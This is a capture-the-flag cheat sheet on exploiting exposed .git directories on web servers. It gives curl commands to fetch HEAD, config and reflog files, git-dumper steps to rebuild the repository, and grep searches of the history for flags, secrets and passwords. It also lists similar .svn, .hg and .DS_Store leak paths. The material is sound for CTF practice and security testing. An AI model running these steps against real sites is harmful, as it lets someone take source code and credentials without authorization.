# Exposed `.git` directory

**Signs**: `GET /.git/HEAD` → `ref: refs/heads/main`; hint "all the changes kept", "old pages".

## Quick wins (no tools)
```bash
curl -s $T/.git/HEAD
curl -s $T/.git/config                 # remote URL, user
curl -s $T/.git/logs/HEAD              # every commit: hash, author, **message** (flags hide here)
curl -s $T/.git/COMMIT_EDITMSG
curl -s $T/.git/packed-refs
```

## What's inside `.git/` (know it by heart — ffuf won't find most of it)
| Path | Plain text? | What it tells you |
|---|---|---|
| `HEAD` | yes | current branch (`ref: refs/heads/main`) |
| `config` | yes | remote URL, sometimes creds (often a decoy) |
| `logs/HEAD` | yes | **every commit/checkout/reset: old hash, new hash, author, message** |
| `logs/refs/heads/<branch>` | yes | same, per branch |
| `COMMIT_EDITMSG` | yes | last commit message |
| `ORIG_HEAD`, `FETCH_HEAD` | yes | hashes from before a reset/merge/fetch → "thrown away" work |
| `refs/heads/<branch>`, `packed-refs` | yes | hash each branch points to |
| `description`, `info/exclude` | yes | rarely useful |
| `index` | binary | list of tracked filenames (`git ls-files` after dump) |
| `objects/xx/yyyy…` | zlib | commits, trees, file contents → needs git-dumper or zlib |

`logs/` is git's **reflog**: it keeps commits even after `git reset` / amend, which is why
"changes thrown away" still show up there.

## Dump and rebuild the repo
```bash
pip install git-dumper
git-dumper $T/.git/ out_repo            # tools/git-dumper.md
cd out_repo
git log --all --oneline --stat          # history, including "removed secret" commits
git log -p --all | grep -n 'flag{'      # diffs of every commit
git show <hash>                         # a specific commit
git stash list; git fsck --lost-found   # dangling objects
grep -rI 'flag{\|SECRET\|password' .
```
Works even without directory listing — git-dumper guesses object paths from refs and packs.

Manual object read (if you know a hash):
```bash
curl -s $T/.git/objects/ab/cdef... | python -c "import zlib,sys;print(zlib.decompress(sys.stdin.buffer.read()))"
```

Also check `/.svn/entries`, `/.svn/wc.db`, `/.hg/`, `/.DS_Store` (lists filenames; `python -m ds_store`).

Seen in: `leak4` (flag in the first commit message → `/.git/logs/HEAD`).
